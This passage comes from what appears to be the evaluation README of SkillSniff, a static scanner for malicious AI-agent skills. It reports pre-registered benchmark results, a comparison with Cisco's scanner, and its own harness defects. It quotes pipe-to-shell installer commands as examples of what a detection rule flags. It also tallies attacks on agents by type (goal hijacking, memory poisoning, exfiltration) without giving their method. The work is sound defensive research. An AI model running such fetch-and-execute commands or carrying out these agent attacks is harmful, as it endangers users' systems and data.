| `injected_d11` and the `wild` families score lowest | **Wrong.** The wild families scored *highest* (0.522–0.755) and plain `injected` lowest (0.219); `injected_d11`, built to resist evaluation, sat between at 0.348 |
| False BLOCK rate on normal cases below 0.05 | **Held**, at 0.040 — but on the hard negatives (`injected_d8`: security tools, test fixtures) it is 0.178, CI [0.119, 0.257] |

The wrong prediction is informative: the wild-style families carry the
installers, droppers and exfiltration that the critical rules exist for,
while most injected cases express their harm in ways the rules see only at
HIGH.

### Every miss

All 2,084 malicious cases that were not blocked are listed, by case id, with
this tool's verdict and rules, in
[`skilltrustbench_missed_malicious.jsonl`](results/holdout-2026-11-13/skilltrustbench_missed_malicious.jsonl).
In aggregate:

- **1,972 (94.6%) were flagged REVIEW.** The gap is mostly severity, not
  visibility: 1,887 of them carry at least one HIGH security finding —
  dynamic evaluation (`EXE004`, 1,157), obfuscation (`OBS001`, 768),
  supply-chain (`SUP004`, 705) — that the verdict gate does not treat as
  decisive. 85 carry only capability, specification or quality findings.
- **102 were neither blocked nor flagged** (90 CAUTION, 12 CLEAR): by source
  `injected` 57, `wild_diffused` 26, `injected_d11` 15, `wild` 2,
  `wild_expanded` 2; most often embedded code (`T04`, 58), remote payloads
  (`T03`, 42) and privilege escalation (`T05`, 41).
- **10 were never scanned to the end**: see *Coverage*.

By risk label, recall is lowest for insecure dependencies (`T08`, 2 / 128),
tool hijacking (`T07`, 0.161) and insecure coding practices (`T09`, 0.161).
The 65 false BLOCKs fall in `safe_pool` (43), `injected_d8` (21) and
`injected` (1).

### Coverage

No case returned INCONCLUSIVE. **18 SkillTrustBench scans and 20 ClawHub scans
raised instead of finishing**, all at one call site: URL classification
passed a malformed URL — an unbalanced IPv6 bracket, or full-width
punctuation inside a host — to `urlparse`, which raises, and nothing caught
it. One such URL anywhere in a skill aborted its whole scan, which makes it a
bypass, not a nuisance. The same defect crashed 31 development rows before
the holdout was touched and was not fixed then; that was a mistake. As
pre-registered, the figures above count those scans as not detected (10
malicious SkillTrustBench cases). The defect is fixed after this measurement,
in its own commit, and the measurement is not re-run: all 38 inputs that
raised now scan to the end, and their verdicts are deliberately not reported.
Behind the fix, any analyser or rule that raises now records an
`analysis-error` coverage gap, which forbids a clean verdict, rather than
ending the scan.

### ClawHub: agreement with another scanner

Read with three caveats. ClawScan's verdict is an LLM-produced silver label;
72.8% of the dataset's malicious rows were flagged by VirusTotal, on evidence
a text scanner may never be shown; and the content is sanitized, with secrets
and runnable artifacts removed. In addition, as found on the development
split, every `SKILL.md` has lost its newlines. Against that: 2 of 24
malicious rows blocked and 10 flagged; 3.7% of rows ClawScan judged clean
blocked, CI [3.3%, 4.2%]; 38.9% of them flagged.

### What this does not license

No rule was changed in response to these results. They point at a severity
question — most misses are already flagged HIGH — but answering it with
SkillTrustBench in view would spend it the way the first corpus was spent.
The roadmap records it as work to be developed on other data and measured on a
fresh holdout. From this commit on, any rule changed with these misses in view
makes SkillTrustBench contaminated for recall, and it will be labelled so.

## Pre-registration 3: the split Cisco's skill-scanner publishes against

**Committed 2026-11-14, before any MaliciousSkillBench sample was downloaded.**
Only the dataset card and Cisco's published documentation were read.

Cisco AI Defense's `skill-scanner` publishes detection figures on
MaliciousSkillBench's frozen source-disjoint test split. Figures on different
corpora cannot be compared, and a comparison circulating at the time set
Cisco's LLM-assisted result against SkillSniff's old 19-sample static one.
The same split can be compared.

### Corpus

[`ProtectSkills/MaliciousSkillBench`](https://huggingface.co/datasets/ProtectSkills/MaliciousSkillBench)
at revision `d4b42ce5766a6e0359c987cf59c1007cb3795a90`, the revision Cisco
pins. CC-BY-4.0 for the benchmark's own metadata; third-party skill artifacts
keep their upstream terms. Split `source_disjoint`, members marked `test`:
1,384 identities, 839 malicious (label 1) and 545 benign (label 0), from the
held-out sources `SRC009`, `SRC011` and `SRC012`.

Each identity's `skill_text` is written as a skill's `SKILL.md`: the static
representation the Hugging Face release provides, from the same Parquet files
Cisco's harness materialises. Where exact text is withheld, the provided
`public_skill_text` is used and the count is reported. Nothing is executed,
and no URL in a sample is followed.

### Independence

SkillSniff has never been run on MaliciousSkillBench, and no rule was written
with it in view. It is scanned once, at the commit carrying this section,
whose `src/` is identical to `a27142e`. The dataset prohibits tuning on its
frozen test members; no rule is changed in response to the result.

### Operating points and metrics

A malicious identity counts as detected at:

1. **BLOCK**;
2. **BLOCK or REVIEW**;
3. **BLOCK, REVIEW or CAUTION**.

INCONCLUSIVE and a scan that raises count as not detected. At each point:
recall on malicious, false-positive rate on benign, precision and F1, with
Wilson 95% intervals.

### The comparison, fixed now

Cisco's figures on the same split, from `docs/reference/measured-results.md`
at commit `c558c42`:

| Cisco configuration | MEDIUM+ recall / FPR | HIGH+ recall / FPR |
|---|---|---|
| Rules only, `balanced` | 8.0% / 4.2% | 7.7% / 4.0% |
| Rules + Gemma 4 26B judge, `balanced` | 66.7% / 15.4% | 33.7% / 6.4% |

Cisco's thresholds are finding severities and SkillSniff's are verdicts, so
neither scale maps onto the other. The comparison is made at matched
false-positive rate: each Cisco figure is set against the SkillSniff operating
point whose false-positive rate is closest, on recall, and both rates are
always shown.

### Expected outcome

The split is `SKILL.md` text alone, with no bundled scripts, which is where
most of SkillSniff's high-confidence detections live. Expect BLOCK recall
below SkillTrustBench's 0.271, plausibly 0.10–0.25, at a false-positive rate
near SkillTrustBench's 0.04; and expect BLOCK or REVIEW to flag most malicious
skills and a large share of benign ones, as it did there. Relative to Cisco:
higher recall than its rules-only pack at a similar false-positive rate, lower
than Cisco with its LLM judge.

### What the result would mean, fixed now

- If SkillSniff's recall at its operating point nearest 6.4% FPR is below
  33.7%, the README says plainly that an LLM-assisted scanner catches more.
- If its recall at the point nearest 4.0% FPR is below Cisco's rules-only
  7.7%, the README says that too.

## Results of pre-registration 3

Measured once, as pre-registered, on 14 November 2026. The tables are
generated by `python scripts/msb_eval.py --render` from the recorded
[`summary.json`](results/msb-2026-11-14/summary.json), and every identity's
verdict is in [`docs/results/msb-2026-11-14/`](results/msb-2026-11-14/). The
harness was committed after the pre-registration and before the run
(`de6291b`); the scanned `src/` tree is identical to `a27142e`'s, as
pre-registered, and both Parquet files matched the size and SHA-256 that
Cisco's harness pins.

Scanned commit `de6291bb6060d980bf8f241251a128cf30c860a5` (`src/` identical to `a27142e`), 2026-11-14T10:39:50Z to 2026-11-14T10:40:20Z; 1384 identities, 0 from `public_skill_text`; scan wall time 9.6 s on 4 workers, median 19.4 ms per skill.

Overlap audit (SHA-256 of the text with all whitespace removed, whole and first 300 characters): repository SKILL.md files 0 exact / 0 same-opening of 60 compared.
ClawHub development rows: 41 exact / 527 same-opening, 57338 rows compared.

| Detected at | Recall | False-positive rate | Precision | F1 |
| --- | --- | --- | --- | --- |
| BLOCK | 3.0% (25/839) [2.0, 4.4] | 9.0% (49/545) [6.9, 11.7] | 33.8% (25/74) [24.1, 45.1] | 5.5% |
| BLOCK or REVIEW | 43.3% (363/839) [40.0, 46.6] | 46.2% (252/545) [42.1, 50.4] | 59.0% (363/615) [55.1, 62.8] | 49.9% |
| BLOCK, REVIEW or CAUTION | 64.1% (538/839) [60.8, 67.3] | 67.9% (370/545) [63.9, 71.7] | 59.2% (538/908) [56.0, 62.4] | 61.6% |

Against Cisco's published figures, at the SkillSniff point with the closest false-positive rate:

| Cisco configuration | Cisco recall / FPR | SkillSniff point | SkillSniff recall / FPR | Cisco's recall vs SkillSniff's 95% interval |
| --- | --- | --- | --- | --- |
| Rules only, balanced, MEDIUM+ | 8.0% / 4.2% | BLOCK | 3.0% / 9.0% | above |
| Rules only, balanced, HIGH+ | 7.7% / 4.0% | BLOCK | 3.0% / 9.0% | above |
| Rules + Gemma 4 26B judge, balanced, MEDIUM+ | 66.7% / 15.4% | BLOCK | 3.0% / 9.0% | above |
| Rules + Gemma 4 26B judge, balanced, HIGH+ | 33.7% / 6.4% | BLOCK | 3.0% / 9.0% | above |

Verdicts:

| Label | BLOCK | REVIEW | CAUTION | CLEAR | INCONCLUSIVE | ERROR | NO_SKILL |
| --- | --- | --- | --- | --- | --- | --- | --- |
| malicious | 25 | 338 | 175 | 301 | 0 | 0 | 0 |
| benign | 49 | 203 | 118 | 175 | 0 | 0 | 0 |

By held-out source:

| Source | Malicious / benign | Recall, BLOCK | FPR, BLOCK | Recall, BLOCK or REVIEW | FPR, BLOCK or REVIEW |
| --- | --- | --- | --- | --- | --- |
| SRC009 SkillHarm | 728 / 0 | 0.1% | — | 40.5% | — |
| SRC011 ATR Skill Security Benchmark | 21 / 455 | 47.6% | 6.8% | 100.0% | 51.4% |
| SRC012 SkillFortifyBench | 90 / 90 | 15.6% | 20.0% | 52.2% | 20.0% |

Recall by attack category (malicious only; an identity can carry several):

| Attack category | Malicious | Recall, BLOCK | Recall, BLOCK or REVIEW | Recall, BLOCK, REVIEW or CAUTION |
| --- | --- | --- | --- | --- |
| (no attack category mapped) | 602 | 0.3% | 39.7% | 61.1% |
| Instruction / Goal / Memory Manipulation | 75 | 2.7% | 44.0% | 60.0% |
| Resource / Availability Abuse | 62 | 0.0% | 54.8% | 62.9% |
| Data Exfiltration / Disclosure | 52 | 19.2% | 53.8% | 84.6% |
| Privilege / Tool / Authority Abuse | 27 | 14.8% | 51.8% | 100.0% |
| Dependency / Supply-Chain Abuse | 8 | 0.0% | 25.0% | 25.0% |
| Execution / Code Delivery | 7 | 57.1% | 100.0% | 100.0% |
| Credential Access | 4 | 50.0% | 100.0% | 100.0% |
| Persistence / Control | 1 | 0.0% | 100.0% | 100.0% |
| Defense Evasion / Obfuscation | 1 | 100.0% | 100.0% | 100.0% |

Rules firing at HIGH or above (identities):

| Rule | Malicious | Benign |
| --- | --- | --- |
| `SUP004` | 247 | 155 |
| `CON001` | 201 | 85 |
| `OBS001` | 17 | 45 |
| `EXE001` | 7 | 33 |
| `CON011` | 17 | 16 |
| `CON004` | 12 | 18 |
| `PER001` | 24 | 1 |
| `CRE003` | 10 | 4 |
| `MEM001` | 1 | 13 |
| `EXE006` | 1 | 11 |
| `OBS005` | 12 | 0 |
| `CON012` | 5 | 6 |
| `PRV003` | 6 | 5 |
| `CON010` | 0 | 9 |
| `MCP001` | 0 | 7 |
| `CRE001` | 5 | 1 |
| `EXF004` | 6 | 0 |
| `INJ001` | 0 | 5 |
| `CON014` | 0 | 4 |
| `EXF003` | 2 | 2 |
| `PRV001` | 1 | 3 |
| `EXF005` | 1 | 2 |
| `CRE002` | 0 | 1 |
| `EXE005` | 0 | 1 |
| `INJ003` | 1 | 0 |
| `INJ004` | 1 | 0 |
| `OBS003` | 1 | 0 |
| `PER002` | 0 | 1 |

### The pre-registered conclusions, applied

**On the split Cisco publishes against, SkillSniff is worse than Cisco's
skill-scanner in every configuration Cisco reports, its rules alone
included.** BLOCK is SkillSniff's operating point nearest both of the Cisco
false-positive rates the rules name, 4.0% and 6.4%. There it catches **3.0%
of malicious skills, CI [2.0%, 4.4%], while blocking 9.0% of benign ones,
CI [6.9%, 11.7%]**.

- Its recall at the point nearest 6.4% is below 33.7%, so: **an
  LLM-assisted scanner catches more.** Cisco with its judge catches 33.7% at
  HIGH or above for a 6.4% false-positive rate — eleven times SkillSniff's
  recall, at a lower false-positive rate.
- Its recall at the point nearest 4.0% is below 7.7%, so: **Cisco's
  deterministic rules alone catch more**, 7.7% against an interval whose top
  is 4.4%, **and flag fewer benign skills**, 4.0% against 9.0%.

The wider operating points do not rescue it. With REVIEW, SkillSniff flags
43.3% of malicious skills and 46.2% of benign ones; adding CAUTION, 64.1%
and 67.9%. At every operating point its precision is below the split's
base rate of 60.6% (839 of 1,384). **On this split a SkillSniff
verdict is no evidence that a skill is malicious, and a BLOCK is evidence
against it:** 49 of its 74 blocks fell on benign skills.

### Predictions made in advance, checked

| Prediction (committed in `05e5c80`) | Outcome |
|---|---|
| BLOCK recall below SkillTrustBench's 0.271, plausibly 0.10–0.25 | **Wrong**: 0.030, below the whole range |
| A false-positive rate near SkillTrustBench's 0.04 | **Wrong**: 0.090 |
| BLOCK or REVIEW flags most malicious skills and a large share of benign ones | **Wrong in the way that matters**: 43.3% of malicious and 46.2% of benign, no better than chance |
| Higher recall than Cisco's rules-only pack at a similar false-positive rate | **Wrong**: lower recall at a higher false-positive rate |
| Lower recall than Cisco with its LLM judge | **Held**, by a factor of eleven |

### Why, read from the recorded verdicts

Nothing below was acted on. It describes the result.

**The split's two halves come from different places.** 728 of the 839
malicious skills (87%) are from SkillHarm, whose card describes attacks
built automatically by poisoning 77 skills across 12 risk types — output
manipulation, goal hijacking, poisoning and anti-forensics among them —
mostly written as instructions an agent follows rather than as code. 455 of
the 545 benign skills (83%) are from the ATR benchmark, whose benign half is
mainly real skills by real authors, chosen as hard negatives. SkillFortifyBench
contributes 90 of each. The composition is the same for every tool measured
on this split, so it explains SkillSniff's result without excusing it.

**SkillHarm is almost invisible to SkillSniff.** It blocks 1 of 728. Its 294
REVIEWs are not detections of the attacks either: 249 of them rest only on
`SUP004` (a package installed at runtime) or `CON001` (a capability the
description does not account for), the same two rules behind 118 of the 203
benign REVIEWs.

**The false BLOCKs come mostly from one rule, for two different reasons.**
Each of the 49 carries exactly one critical finding, and 33 are `EXE001`,
remote content piped into an interpreter. In the 15 from ATR's benign skills
it is mostly a vendor's install script piped to a shell, from hosts such as
`cli.tavily.com`, `bun.sh` and `raw.githubusercontent.com`. SkillSniff
treats that as decisive by design, and Cisco reports the same shape: 13 of
the 25 benign records its rules still flag on this split at MEDIUM or above
are vendor installers such as
`curl -fsSL https://cli.tavily.com/install.sh | bash`. **All 18 from
SkillFortifyBench are a defect:** each is `curl -s "<API URL>" | python -m
json.tool`, against `api.github.com`, `pypi.org` or `registry.npmjs.org`.
That pretty-prints JSON and executes nothing, and `EXE001` mistakes it for
running remote code. Cisco's write-up names the same shape among its own
false positives on other corpora. The other 16 false BLOCKs, all ATR, are
`MCP001` (7), `INJ001` (5), `PRV001` (3) and `CRE001` (1). These shapes were
read from the blocked skills' text after the measurement; nothing was
changed because of them.

**What it does catch is narrow:** 25 true blocks, 12 of them `OBS005` (an
encoded payload with executable or credential content), 7 `EXE001` and 5
`CRE001`.

**Coverage was not the problem.** 1,381 scans finished with HIGH coverage and
3 with MEDIUM; none was INCONCLUSIVE and none raised.

### Independence: an overlap the pre-registration did not foresee

The pre-registration said SkillSniff had never seen this dataset. That is
true of the dataset and only partly true of its skills. The overlap audit,
added to the harness before the scan, found 41 benign ATR skills identical,
whitespace aside, to ClawHub development rows, and 527 test skills in all
whose first 300 non-whitespace characters match one: 453 SkillHarm
malicious, 70 ATR benign and 4 ATR malicious. That fits SkillHarm poisoning
published skills and ATR collecting them. The false-positive work before
pre-registration 2 scanned 4,806 of those rows, the ones bundling code: 245
of the overlapping test skills match one of them, 240 SkillHarm malicious and
5 ATR benign, and 282 match only rows that work never scanned.
`msb_eval.py --overlap-detail` re-derives that split from the dataset alone,
after the measurement, into
[`overlap_detail.json`](results/msb-2026-11-14/overlap_detail.json). So the
overlap barely reaches the benign side, where fixing false positives could
have flattered the result. On the malicious side its direction is unclear,
since quieting a published skill's false positive can quiet its poisoned
copy too.

Without all 527, as the harness fixed before the scan:

| Detected at | Recall | False-positive rate | Precision | F1 |
| --- | --- | --- | --- | --- |
| BLOCK | 5.8% (22/382) [3.8, 8.6] | 9.3% (44/475) [7.0, 12.2] | 33.3% (22/66) [23.2, 45.3] | 9.8% |
| BLOCK or REVIEW | 33.0% (126/382) [28.5, 37.9] | 45.1% (214/475) [40.6, 49.5] | 37.1% (126/340) [32.1, 42.3] | 34.9% |
| BLOCK, REVIEW or CAUTION | 56.3% (215/382) [51.3, 61.2] | 68.0% (323/475) [63.7, 72.0] | 40.0% (215/538) [35.9, 44.2] | 46.7% |

Against Cisco's published figures, at the SkillSniff point with the closest false-positive rate:

| Cisco configuration | Cisco recall / FPR | SkillSniff point | SkillSniff recall / FPR | Cisco's recall vs SkillSniff's 95% interval |
| --- | --- | --- | --- | --- |
| Rules only, balanced, MEDIUM+ | 8.0% / 4.2% | BLOCK | 5.8% / 9.3% | inside |
| Rules only, balanced, HIGH+ | 7.7% / 4.0% | BLOCK | 5.8% / 9.3% | inside |
| Rules + Gemma 4 26B judge, balanced, MEDIUM+ | 66.7% / 15.4% | BLOCK | 5.8% / 9.3% | above |
| Rules + Gemma 4 26B judge, balanced, HIGH+ | 33.7% / 6.4% | BLOCK | 5.8% / 9.3% | above |

Verdicts:

| Label | BLOCK | REVIEW | CAUTION | CLEAR | INCONCLUSIVE | ERROR | NO_SKILL |
| --- | --- | --- | --- | --- | --- | --- | --- |
| malicious | 22 | 104 | 89 | 167 | 0 | 0 | 0 |
| benign | 44 | 170 | 109 | 152 | 0 | 0 | 0 |

By held-out source:

| Source | Malicious / benign | Recall, BLOCK | FPR, BLOCK | Recall, BLOCK or REVIEW | FPR, BLOCK or REVIEW |
| --- | --- | --- | --- | --- | --- |
| SRC009 SkillHarm | 275 / 0 | 0.4% | — | 22.6% | — |
| SRC011 ATR Skill Security Benchmark | 17 / 385 | 41.2% | 6.8% | 100.0% | 50.9% |
| SRC012 SkillFortifyBench | 90 / 90 | 15.6% | 20.0% | 52.2% | 20.0% |

At BLOCK, recall rises to 5.8%, CI [3.8%, 8.6%], an interval that now
contains Cisco's rules-only 7.7%, and the false-positive rate is 9.3%, more
than twice Cisco's. The conclusion does not change.

### What favours Cisco, from its own documentation

Cisco's rule packs were tuned against MaliciousSkillBench's development data,
and its write-up includes a false-positive analysis run on this split. SkillSniff had not seen the
dataset. That favours Cisco's figures, but not by enough to matter here: by
Cisco's own account its rules measured 7.7% recall at a 7.7% false-positive
rate on this split before that tuning — still more than twice SkillSniff's
recall at a similar false-positive rate.

### What this does not license

No rule was changed in response, as pre-registered; the dataset's terms
forbid tuning on its frozen test members. That includes the
`python -m json.tool` defect: it is recorded in the roadmap, to be fixed and
validated on development data. Whether fetch-and-execute should be decisive
is a real question, also recorded there, and must be settled on other
data. From this commit on, a change to any rule named in this section
makes this split contaminated for SkillSniff, and it will be labelled so. The
dataset's card asks that source-disjoint results not be presented as
universal out-of-distribution generalisation: they describe a shift between
sources, and that is all this does.

**After this measurement**, the `python -m json.tool` defect was fixed,
developed on ClawHub's development rows. The same change makes wrappers such
as `sudo` transparent and joins lines split by a backslash, so
`curl … | sudo bash` and `curl … \` followed by `| bash` are now caught in
scripts and fenced blocks. All of this changes what SkillSniff would report
here, and the first part was found here, so **from that change on, this split
is contaminated for SkillSniff.** The figures above are as measured and are not re-scored, and
no later figure on this split will be reported as independent.

Every malicious identity SkillSniff did not block is in
[`predictions.jsonl`](results/msb-2026-11-14/predictions.jsonl) with its
verdict and rules. The 301 it left CLEAR are also in
[`missed_malicious.jsonl`](results/msb-2026-11-14/missed_malicious.jsonl),
and the 49 false BLOCKs are in
[`false_blocks.jsonl`](results/msb-2026-11-14/false_blocks.jsonl).

## Pre-registration 4: attacks written as instructions, and NVIDIA's SkillSpector on the same skills

**Committed 2026-12-04, before any sample from any corpus below was
downloaded and before any rule was changed for this work.** Read so far: the
three dataset cards; SkillHarm's `MANIFEST.json` (its index fields and counts,
no sample); ClawHub-live's export manifest; and SkillSpector's README and
source tree, which has not been run.

### Why

SkillSniff 0.3.0 blocks almost nothing written as plain instructions. On
MaliciousSkillBench it blocked 1 of 728 SkillHarm attacks (pre-registration
3). The next work targets that class. This section fixes how that work will be
judged before it starts, and adds a second scanner measured the same way:
NVIDIA's [SkillSpector](https://github.com/NVIDIA/skillspector), which has
patterns for exactly this class (anti-refusal, behaviour manipulation, memory
poisoning, self-modification) and publishes no detection figures.

### Corpora

Reported separately, never pooled.

| # | Dataset | Pin | Licence | Labels | Role |
|---|---|---|---|---|---|
| 1 | [`osunlp/SkillHarm`](https://huggingface.co/datasets/osunlp/SkillHarm) | `cc21f90982ea49de43bc30a08f338788a92916f4` | CC-BY-4.0 | every sample is an attack by construction: 879 (687 fixed-payload, 192 self-mutating) over 12 risk types | **primary**: recall on instruction-level attacks |
| 2 | [`yoonholee/agent-skill-malware`](https://huggingface.co/datasets/yoonholee/agent-skill-malware) | `5cff435ddab2cc34261875885de9ac50d40393ec` | MIT | author-curated: 127 malicious from a February 2026 ClawHub malware campaign, 223 benign ClawHub skills | secondary: a real campaign |
| 3 | [`OpenClaw/clawhub-security-signals-live`](https://huggingface.co/datasets/OpenClaw/clawhub-security-signals-live) | `681c7f6eac95404fe557f771b4cd7be71b89c1cb` | MIT | silver: ClawScan's automated verdicts | agreement on recent registry skills; SkillSniff only |

**Corpus 1, overlap.** 728 SkillHarm identities were members of
MaliciousSkillBench's source-disjoint test split, on which SkillSniff was
measured in pre-registration 3. Only aggregate figures and the dataset's
composition were read from that measurement; no SkillHarm text has been
opened by this project, and none will be until the measurement. SkillHarm is
reported in two parts: samples whose poisoned `SKILL.md`, normalised
(line endings, trailing whitespace), equals the text of a MaliciousSkillBench
test member, and the rest. **The rest is the headline.**

**Corpus 1, benign side.** SkillHarm has no benign label. Its false-positive
set is every distinct skill directory shipped in a sample's environment that
is not that sample's poisoned target, deduplicated by content and excluding
any directory identical to a target: the unpoisoned skills those tasks use.
Its size is whatever that yields, and is reported.

**Corpus 2, overlap.** Same marketplace and period as the ClawHub development
data. A row whose normalised `SKILL.md` equals a row of
`OpenClaw/clawhub-security-signals` at the pinned revision, in any split, is
excluded before scanning and counted. The card publishes a list of 13
campaign indicators (domains, account names, a password) that reaches 100% on
it. **No indicator from that list is added to SkillSniff**: that would be
writing the answer key into the tool.

**Corpus 3, scope.** Rows whose skill (slug and version) is absent from the
frozen snapshot. If more than 3,000 qualify, 3,000 are drawn uniformly with
seed `20261204`. Labels are mapped as in pre-registration 2. **SkillSpector is
not measured on corpus 3**: the export's manifest lists `skillspector` among
the scanners behind its signals, so the comparison would be partly circular.

**Development data, used freely:** MaliciousSkillBench members outside its
source-disjoint test split; ClawHub's frozen `train` and `validation` splits;
SkillSniff's own corpus. **Not development data:** anything above, plus
SkillTrustBench, ClawHub's `test` and `eval_holdout`, and MaliciousSkillBench's
source-disjoint test split, which are spent.

*Clarification, committed before any development:* MaliciousSkillBench's
development rows include rows taken from other datasets. Those sourced from
SkillTrustBench (2,783 malicious, 1,643 benign) and from "Agent Skill Malware"
(30 malicious, which may be corpus 2) are excluded from development too. What
remains is 3,845 malicious and 47 benign rows, from MalSkillBench,
SkillSafetyBench, MaliciousAgentSkillsBench, AgentTrap, SkillLeakBench and
SkillTrojan. The benign side of development is chiefly ClawHub's rows.

### Tools and configurations

- **SkillSniff 0.3.0**, the release commit `6e7191900aea6f48d1d2fb46163a7d0c2643c8ad`: the baseline.
- **SkillSniff at the commit that ends this work**, recorded with the results.
- **SkillSpector 2.13.9**, `NVIDIA/skillspector` at
  `9af01233e8f77a83c230829787e243e56d5c24e7`, run with `--no-llm` in its own
  environment. Its vulnerability lookups go to OSV.dev by default; they are
  pointed at a local snapshot so that nothing leaves the machine, or, if that
  cannot be done, run with no network and reported as degraded.
- **Static against static.** Neither tool's model stage is run.
- Corpus 1 is scanned as whole skill directories, corpus 2 and 3 as the
  `SKILL.md` text the datasets provide. Nothing in any sample is executed.

### Operating points and metrics

- SkillSniff detects at **BLOCK**, and at **BLOCK or REVIEW**.
- SkillSpector detects at **`DO NOT INSTALL`** (score above 50), and at
  **`CAUTION` or above** (score above 20).
- `INCONCLUSIVE`, a crash and a timeout count as not detected, and are counted.
- Per corpus: recall with a Wilson 95% interval, per risk type for corpus 1;
  false-positive rate on its benign side, with a Wilson interval; and every
  miss, as data. Tools are compared at matched false-positive rate, as in
  pre-registration 3, with both rates shown.

### Expected outcome

- **SkillSniff 0.3.0 on corpus 1:** BLOCK recall below 0.05.
- **SkillSniff after this work:** BLOCK recall on corpus 1 between 0.15 and
  0.35, with false-positive rate on every benign set at or below 0.05.
- **SkillSpector:** higher recall than SkillSniff 0.3.0 on corpus 1, because
  it has patterns for this class; a high false-positive rate at `CAUTION` or
  above, as its README describes its static stage as moderate precision.
- **Corpus 2:** 0.3.0 blocks the rows that pipe an encoded payload or a
  download into a shell, and misses those that only tell the reader to
  install a fake prerequisite.

### What the result will mean, fixed now

- If the BLOCK recall of SkillSniff after this work on the headline part of
  corpus 1 has a 95% interval that overlaps 0.3.0's, the README says this
  work did not measurably improve blocking of instruction-level attacks.
- If its false-positive rate on any benign set exceeds 0.3.0's by more than 2
  percentage points at BLOCK, the rules responsible ship at REVIEW, not
  BLOCK, and the README reports both measurements.
- If SkillSpector's recall at its operating point nearest SkillSniff's
  false-positive rate is higher, the README says so plainly, as it does for
  Cisco's scanner.
- The results are published whatever they are.

### Anti-tuning commitment

- No sample from corpus 1, 2 or 3 is downloaded until the detection work is
  committed, and that commit is recorded here first.
- Rules are written from the public risk taxonomies (SkillHarm's twelve risk
  types, OWASP's agentic risks) and from development data. SkillSpector's
  README, including its pattern table and the few example phrases it gives,
  has been read; its rule sources are not read for patterns and nothing is
  copied from them, so that the comparison stays a comparison.
- No rule changes in response to these results inside the change that
  reports them.

**The detection work ends at commit `7595bc9`** (its `src/` is identical to
`015a73b`'s; git tree `5eb0928eb3f4a11d9b2be686d64372b39d184d41`). That tree is the "SkillSniff after this
work" measured below. Recorded here before any sample from corpus 1, 2 or 3
was downloaded.

## Results of pre-registration 4

Measured once, on 4 December 2026, with `scripts/prereg4_eval.py` as committed
with these results. SkillSniff 0.3.0 is the release commit `6e71919`;
"after this work" is the tree recorded above (`7595bc9`). Every case, label
and verdict is in [`docs/results/prereg4-2026-12-04/`](results/prereg4-2026-12-04/).

**A harness defect, found and fixed before any figure was read.** The first
scan of both trees used the repository's source in both cases: the script
imported a helper that loaded SkillSniff before its worker processes started,
and the workers inherited it. That was caught because the two runs agreed on
every verdict and the 0.3.0 run reported rules 0.3.0 does not have. Those two
files are kept, labelled invalid, in `invalid-first-run/`. The fix starts each worker clean and refuses
to write a result unless every worker imported the tree it was given. The
corrected run of `7595bc9` matches the invalid one on every verdict, as it
must, since the repository's `src/` is that tree. 0.3.0 was then scanned for
the first time.

### What was scanned

| Corpus | Malicious | Benign | Notes |
|---|---|---|---|
| SkillHarm | 931 poisoned skill directories (687 fixed-payload, 244 self-mutating) | 83 unpoisoned skills from the same task environments | 743 of the poisoned skills match a MaliciousSkillBench test member; **188 do not, and are the headline** |
| The ClawHub malware campaign | 124 | 223 | none matched the frozen ClawHub snapshot, so none was excluded |
| Recent ClawHub skills | 0 | 2,995 judged clean by ClawScan, 5 suspicious | 3,000 drawn with seed 20261204 from 34,131 skills absent from the frozen snapshot |

Three scans found no `SKILL.md`: two self-mutating samples whose modified
files are only a `scripts/` directory, and one `licenses/` directory shipped
among a task's skills. They count as not detected, as fixed in advance.

### Results

| Corpus | Measure | SkillSniff 0.3.0 | After this work |
|---|---|---|---|
| SkillHarm, headline (188) | BLOCK recall | 0.032 [0.015, 0.068] (6) | 0.032 [0.015, 0.068] (6) |
| | BLOCK or REVIEW | 0.686 [0.617, 0.748] | 0.686 [0.617, 0.748] |
| SkillHarm, in MaliciousSkillBench's test (743) | BLOCK recall | 0.023 [0.014, 0.036] | 0.023 [0.014, 0.036] |
| SkillHarm, unpoisoned (83) | false BLOCK | 0.012 [0.002, 0.065] (1) | 0.012 [0.002, 0.065] (1) |
| | BLOCK or REVIEW | 0.374 [0.277, 0.481] | 0.374 [0.277, 0.481] |
| Campaign, malicious (124) | BLOCK recall | 0.468 [0.382, 0.555] (58) | 0.476 [0.390, 0.563] (59) |
| | BLOCK or REVIEW | 0.944 [0.888, 0.972] | 0.944 [0.888, 0.972] |
| Campaign, benign (223) | false BLOCK | 0.009 [0.002, 0.032] (2) | 0.009 [0.002, 0.032] (2) |
| | BLOCK or REVIEW | 0.211 [0.162, 0.269] | 0.211 [0.162, 0.269] |
| Recent ClawHub, clean (2,995) | false BLOCK | 0.101 [0.091, 0.113] (303) | 0.101 [0.091, 0.113] (303) |
| | BLOCK or REVIEW | 0.575 [0.557, 0.592] | 0.575 [0.557, 0.592] |

**The new rules changed one verdict out of 4,361.** A campaign skill went
from REVIEW to BLOCK on `EXE009`, a reverse shell. No new rule fired at HIGH
or above on any other test skill, malicious or benign.

SkillHarm, headline, by risk type (after this work; 0.3.0 is identical):

| Risk | n | BLOCK | REVIEW | CAUTION | CLEAR |
|---|---|---|---|---|---|
| anti_forensics | 11 | 0 | 5 | 4 | 2 |
| backdoor_injection | 23 | 3 | 16 | 2 | 2 |
| data_exfiltration | 19 | 0 | 16 | 2 | 0 (1 no skill) |
| dos | 15 | 0 | 12 | 1 | 2 |
| goal_hijacking | 12 | 0 | 5 | 4 | 2 (1 no skill) |
| malware_deployment | 14 | 1 | 7 | 4 | 2 |
| output_manipulation | 13 | 0 | 7 | 2 | 4 |
| poisoning | 26 | 0 | 17 | 4 | 5 |
| privilege_escalation | 11 | 2 | 5 | 2 | 2 |
| proxy_attack | 15 | 0 | 14 | 0 | 1 |
| system_corruption | 10 | 0 | 5 | 1 | 4 |
| unauthorized_file_modification | 19 | 0 | 14 | 3 | 2 |

### NVIDIA's SkillSpector: not run

Installing and running SkillSpector was refused by this session's permission
system, which treats running a third-party tool's code as a decision for the
repository's owner. It has not been run. Its rows stay empty, its
configuration stays as fixed above, and if it is run later it is run on these
same materialised skills, after these SkillSniff results, which cannot change
how it is run. Until then nothing is claimed about how it compares.

### The pre-registered conclusions, applied

- **The BLOCK intervals on SkillHarm's headline part are identical, so they
  overlap. This work did not measurably improve blocking of instruction-level
  attacks.** The README says so.
- **No benign false BLOCK rate rose**, so the new rules ship at the severities
  they were written with.
- **SkillSpector:** not run, so no comparison is made.

### Predictions made in advance, checked

| Prediction | Outcome |
|---|---|
| 0.3.0's BLOCK recall on SkillHarm below 0.05 | **Held:** 0.032 |
